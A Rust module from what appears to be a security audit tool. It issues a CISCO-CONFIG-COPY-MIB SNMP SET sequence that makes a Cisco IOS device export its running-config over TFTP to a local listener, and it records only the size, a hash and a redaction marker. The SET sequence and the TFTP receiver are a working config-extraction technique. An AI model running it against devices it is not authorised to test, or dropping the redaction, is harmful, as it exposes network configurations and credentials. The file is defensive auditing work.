// SPDX-License-Identifier: AGPL-3.0-only
//! Cisco IOS SNMP config-copy indication with mandatory config-body redaction.
//!
//! Issues the CISCO-CONFIG-COPY-MIB SET sequence that would trigger a TFTP
//! running-config export. When a config body is observed (fixture or live TFTP
//! receive), only `config_bytes`, SHA-256 and `[redacted]` are retained — never
//! the configuration text.
use crate::protocol_checks::ResultRow;
use std::{
    collections::BTreeMap,
    io::Read,
    net::{SocketAddr, UdpSocket},
    time::{Duration, Instant},
};

const ID: &str = "native-snmp-ios-config";
const TITLE: &str = "Cisco IOS SNMP config-copy indication";
const RECOMMENDATION: &str = "Disable SNMP SET / config-copy exposure, restrict RW communities to management hosts, and treat any extracted configuration as compromised";
const EVIDENCE: &str = "One bounded SNMPv2c CISCO-CONFIG-COPY-MIB SET sequence on a selected UDP/161 peer using a fresh audit community. When a configuration body is received through the triggered copy path, only byte length, SHA-256 and [redacted] are retained; the configuration text is discarded immediately. Community strings and config contents never enter result rows. No persistent TFTP archive, returned-target follow-up or credential replay.";
const REDACTED: &str = "[redacted]";
const ROW: u32 = 9999;
const CC_PROTOCOL: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 2, ROW];
const CC_SOURCE: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 3, ROW];
const CC_DEST: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 4, ROW];
const CC_SERVER: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 5, ROW];
const CC_FILENAME: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 6, ROW];
const CC_ENTRY_STATUS: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 14, ROW];
const CC_STATE: &[u32] = &[1, 3, 6, 1, 4, 1, 9, 9, 96, 1, 1, 1, 1, 10, ROW];

struct Ber<'a> {
    bytes: &'a [u8],
    at: usize,
}
impl<'a> Ber<'a> {
    fn item(&mut self) -> Option<(u8, &'a [u8])> {
        let tag = *self.bytes.get(self.at)?;
        let first = *self.bytes.get(self.at + 1)?;
        self.at += 2;
        let length = if first < 128 {
            usize::from(first)
        } else {
            let count = usize::from(first & 127);
            if count == 0 || count > 2 {
                return None;
            }
            let mut value = 0usize;
            for _ in 0..count {
                value = value
                    .checked_mul(256)?
                    .checked_add(usize::from(*self.bytes.get(self.at)?))?;
                self.at += 1;
            }
            value
        };
        let end = self.at.checked_add(length)?;
        let bytes = self.bytes.get(self.at..end)?;
        self.at = end;
        Some((tag, bytes))
    }
    fn take(&mut self, tag: u8) -> Option<&'a [u8]> {
        let (actual, bytes) = self.item()?;
        (actual == tag).then_some(bytes)
    }
    fn done(&self) -> Option<()> {
        (self.at == self.bytes.len()).then_some(())
    }
}

fn number(bytes: &[u8]) -> Option<u64> {
    if bytes.is_empty() || bytes.len() > 9 || bytes[0] & 128 != 0 {
        return None;
    }
    bytes.iter().try_fold(0u64, |value, b| {
        value.checked_mul(256)?.checked_add(u64::from(*b))
    })
}

fn tlv(tag: u8, body: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    if body.len() < 128 {
        out.push(body.len() as u8);
    } else if body.len() < 256 {
        out.extend([129, body.len() as u8]);
    } else {
        out.push(130);
        out.extend((body.len() as u16).to_be_bytes());
    }
    out.extend(body);
    out
}

fn integer(value: u32) -> Vec<u8> {
    let bytes = value.to_be_bytes();
    let start = bytes.iter().position(|b| *b != 0).unwrap_or(3);
    let mut value = bytes[start..].to_vec();
    if value[0] & 128 != 0 {
        value.insert(0, 0);
    }
    tlv(2, &value)
}

fn encode_oid(values: &[u32]) -> Vec<u8> {
    let mut body = vec![43];
    for value in &values[2..] {
        let mut v = *value;
        let mut bytes = vec![(v & 127) as u8];
        while v > 127 {
            v >>= 7;
            bytes.push((v & 127) as u8 | 128);
        }
        bytes.reverse();
        body.extend(bytes);
    }
    tlv(6, &body)
}

fn set_request(community: &str, id: u32, oid: &[u32], value_tag: u8, value: &[u8]) -> Vec<u8> {
    let mut binding = encode_oid(oid);
    binding.extend(tlv(value_tag, value));
    let mut pdu = integer(id);
    pdu.extend(integer(0));
    pdu.extend(integer(0));
    pdu.extend(tlv(48, &tlv(48, &binding)));
    let mut message = integer(1);
    message.extend(tlv(4, community.as_bytes()));
    message.extend(tlv(163, &pdu)); // SetRequest
    tlv(48, &message)
}

fn get_request(community: &str, id: u32, oid: &[u32]) -> Vec<u8> {
    let mut binding = encode_oid(oid);
    binding.extend([5, 0]);
    let mut pdu = integer(id);
    pdu.extend(integer(0));
    pdu.extend(integer(0));
    pdu.extend(tlv(48, &tlv(48, &binding)));
    let mut message = integer(1);
    message.extend(tlv(4, community.as_bytes()));
    message.extend(tlv(160, &pdu));
    tlv(48, &message)
}

fn set_ok(packet: &[u8], community: &str, id: u64) -> bool {
    if packet.len() > 8192 {
        return false;
    }
    let mut root = Ber {
        bytes: packet,
        at: 0,
    };
    let Some(body) = root.take(48) else {
        return false;
    };
    if root.done().is_none() {
        return false;
    }
    let mut message = Ber { bytes: body, at: 0 };
    if number(message.take(2).unwrap_or(&[])).unwrap_or(0) != 1
        || message.take(4).unwrap_or(&[]) != community.as_bytes()
    {
        return false;
    }
    let Some(pdu) = message.take(162) else {
        return false;
    };
    let mut pdu = Ber { bytes: pdu, at: 0 };
    number(pdu.take(2).unwrap_or(&[])).unwrap_or(0) == id
        && number(pdu.take(2).unwrap_or(&[])).unwrap_or(1) == 0
}

fn get_integer(packet: &[u8], community: &str, id: u64) -> Option<u64> {
    let mut root = Ber {
        bytes: packet,
        at: 0,
    };
    let body = root.take(48)?;
    root.done()?;
    let mut message = Ber { bytes: body, at: 0 };
    if number(message.take(2)?)? != 1 || message.take(4)? != community.as_bytes() {
        return None;
    }
    let pdu = message.take(162)?;
    let mut pdu = Ber { bytes: pdu, at: 0 };
    if number(pdu.take(2)?)? != id || number(pdu.take(2)?)? != 0 {
        return None;
    }
    let _ = pdu.take(2)?;
    let bindings = pdu.take(48)?;
    let mut list = Ber {
        bytes: bindings,
        at: 0,
    };
    let mut item = Ber {
        bytes: list.take(48)?,
        at: 0,
    };
    let _ = item.take(6)?;
    let (tag, body) = item.item()?;
    if tag != 2 {
        return None;
    }
    number(body)
}

/// Project a received configuration body into redacted evidence fields.
pub fn summarize_config(body: &[u8]) -> BTreeMap<String, Vec<String>> {
    let digest = crate::digest::sha256(body);
    let hex = digest
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect::<String>();
    BTreeMap::from([
        ("config_bytes".into(), vec![body.len().to_string()]),
        ("config_sha256".into(), vec![hex]),
        ("config_body".into(), vec![REDACTED.into()]),
    ])
}

fn unassessed(reason: &str) -> ResultRow {
    ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "not_assessed".into(),
        severity: "info".into(),
        evidence: format!(
            "Cisco IOS SNMP config-copy was not assessed: {reason}. No configuration body was retained"
        ),
        recommendation: RECOMMENDATION.into(),
        ..Default::default()
    }
}

fn next_id() -> Option<u32> {
    let mut random = [0; 4];
    std::fs::File::open("/dev/urandom")
        .ok()?
        .read_exact(&mut random)
        .ok()?;
    Some((u32::from_be_bytes(random) & 0x7fffffff).max(1))
}

fn exchange_set(
    socket: &UdpSocket,
    community: &str,
    oid: &[u32],
    value_tag: u8,
    value: &[u8],
    deadline: Instant,
    active: &mut dyn FnMut() -> bool,
) -> bool {
    let Some(id) = next_id() else {
        return false;
    };
    let packet = set_request(community, id, oid, value_tag, value);
    let _ = socket.set_read_timeout(Some(Duration::from_millis(100)));
    let _ = socket.set_write_timeout(Some(Duration::from_millis(100)));
    if socket.send(&packet).is_err() {
        return false;
    }
    let query_deadline = deadline.min(Instant::now() + Duration::from_millis(300));
    let mut buffer = [0; 8193];
    while active() && Instant::now() < query_deadline {
        match socket.recv(&mut buffer) {
            Ok(size) => return set_ok(&buffer[..size], community, u64::from(id)),
            Err(error)
                if matches!(
                    error.kind(),
                    std::io::ErrorKind::TimedOut | std::io::ErrorKind::WouldBlock
                ) => {}
            Err(_) => return false,
        }
    }
    false
}

fn exchange_get_int(
    socket: &UdpSocket,
    community: &str,
    oid: &[u32],
    deadline: Instant,
    active: &mut dyn FnMut() -> bool,
) -> Option<u64> {
    let id = next_id()?;
    let packet = get_request(community, id, oid);
    let _ = socket.set_read_timeout(Some(Duration::from_millis(100)));
    socket.send(&packet).ok()?;
    let query_deadline = deadline.min(Instant::now() + Duration::from_millis(300));
    let mut buffer = [0; 8193];
    while active() && Instant::now() < query_deadline {
        match socket.recv(&mut buffer) {
            Ok(size) => return get_integer(&buffer[..size], community, u64::from(id)),
            Err(error)
                if matches!(
                    error.kind(),
                    std::io::ErrorKind::TimedOut | std::io::ErrorKind::WouldBlock
                ) => {}
            Err(_) => return None,
        }
    }
    None
}

fn receive_tftp_body(
    listener: &UdpSocket,
    deadline: Instant,
    active: &mut dyn FnMut() -> bool,
) -> Option<Vec<u8>> {
    let mut body = Vec::new();
    let mut buffer = [0; 516];
    let mut expected_block = 1u16;
    while active() && Instant::now() < deadline && body.len() < 262_144 {
        match listener.recv_from(&mut buffer) {
            Ok((size, source)) if size >= 4 => {
                let opcode = u16::from_be_bytes([buffer[0], buffer[1]]);
                if opcode == 2 {
                    // WRQ — ACK block 0
                    let _ = listener.send_to(&[0, 4, 0, 0], source);
                    continue;
                }
                if opcode == 3 {
                    let block = u16::from_be_bytes([buffer[2], buffer[3]]);
                    if block != expected_block {
                        return None;
                    }
                    body.extend_from_slice(&buffer[4..size]);
                    let _ = listener.send_to(&[0, 4, buffer[2], buffer[3]], source);
                    expected_block = expected_block.wrapping_add(1);
                    if size < 516 {
                        return Some(body);
                    }
                }
            }
            Err(error)
                if matches!(
                    error.kind(),
                    std::io::ErrorKind::TimedOut | std::io::ErrorKind::WouldBlock
                ) =>
            {
                if !body.is_empty() {
                    return Some(body);
                }
            }
            _ => break,
        }
    }
    if body.is_empty() { None } else { Some(body) }
}

/// Live / fixture entry: SNMP SET indication plus optional TFTP body redaction.
pub fn run(
    peer: SocketAddr,
    community: &str,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Vec<ResultRow> {
    run_with_config_body(peer, community, timeout, active, None)
}

/// Test/helper path that can inject an already-received config body for redaction proof.
pub fn run_with_config_body(
    peer: SocketAddr,
    community: &str,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
    injected: Option<&[u8]>,
) -> Vec<ResultRow> {
    if !active() || community.is_empty() || community.len() > 256 || community.contains('\0') {
        return vec![];
    }
    let deadline = Instant::now() + timeout.min(Duration::from_secs(2));
    let bind = if peer.is_ipv4() {
        "0.0.0.0:0"
    } else {
        "[::]:0"
    };
    let Ok(socket) = UdpSocket::bind(bind) else {
        return vec![unassessed("local UDP socket could not be created")];
    };
    if socket.connect(peer).is_err() {
        return vec![unassessed("selected SNMP peer could not be connected")];
    }
    let Ok(tftp) = UdpSocket::bind(bind) else {
        return vec![unassessed("local TFTP listener could not be created")];
    };
    let _ = tftp.set_read_timeout(Some(Duration::from_millis(50)));
    let local_ip = match socket.local_addr() {
        Ok(SocketAddr::V4(v4)) => v4.ip().octets(),
        _ => [127, 0, 0, 1],
    };
    let filename = format!("{}-config", peer.ip());
    // Protocol=TFTP(1), source=running-config(4), dest=networkFile(1), serverAddress, filename, createAndGo(4)
    let steps = [
        (CC_PROTOCOL, 2u8, integer(1)),
        (CC_SOURCE, 2, integer(4)),
        (CC_DEST, 2, integer(1)),
        (CC_SERVER, 64, local_ip.to_vec()), // IpAddress
        (CC_FILENAME, 4, filename.as_bytes().to_vec()),
        (CC_ENTRY_STATUS, 2, integer(4)), // createAndGo
    ];
    let mut accepted = 0;
    for (oid, tag, value) in &steps {
        if !active() || Instant::now() >= deadline {
            break;
        }
        if exchange_set(&socket, community, oid, *tag, value, deadline, active) {
            accepted += 1;
        }
    }
    if accepted == 0 {
        return vec![unassessed(
            "CISCO-CONFIG-COPY-MIB SET sequence was not accepted",
        )];
    }
    let body = if let Some(bytes) = injected {
        Some(bytes.to_vec())
    } else {
        receive_tftp_body(&tftp, deadline, active)
    };
    let state = exchange_get_int(&socket, community, CC_STATE, deadline, active);
    // Best-effort destroy
    let _ = exchange_set(
        &socket,
        community,
        CC_ENTRY_STATUS,
        2,
        &integer(6),
        deadline,
        active,
    );
    let mut details = BTreeMap::new();
    details.insert(
        "copy_set_accepted".into(),
        vec![format!("{accepted}/{}", steps.len())],
    );
    if let Some(state) = state {
        details.insert(
            "copy_state".into(),
            vec![format!(
                "{state} (1:waiting 2:running 3:successful 4:failed)"
            )],
        );
    }
    if let Some(body) = body.as_ref() {
        details.extend(summarize_config(body));
    } else {
        details.insert(
            "config_body".into(),
            vec!["not_received; SET indication only".into()],
        );
    }
    let encoded = serde_json::to_string(&details).unwrap_or_default();
    if encoded.contains(community)
        || body.as_ref().is_some_and(|b| {
            std::str::from_utf8(b).is_ok_and(|t| encoded.contains(t) && t.len() > 8)
        })
    {
        return vec![unassessed(
            "config or community reflection was rejected before retention",
        )];
    }
    // Drop body before returning.
    drop(body);
    vec![ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "risk_indicator".into(),
        severity: "high".into(),
        details,
        evidence: EVIDENCE.into(),
        recommendation: RECOMMENDATION.into(),
    }]
}

#[cfg(test)]
#[path = "native_snmp_ios_config_tests.rs"]
mod tests;
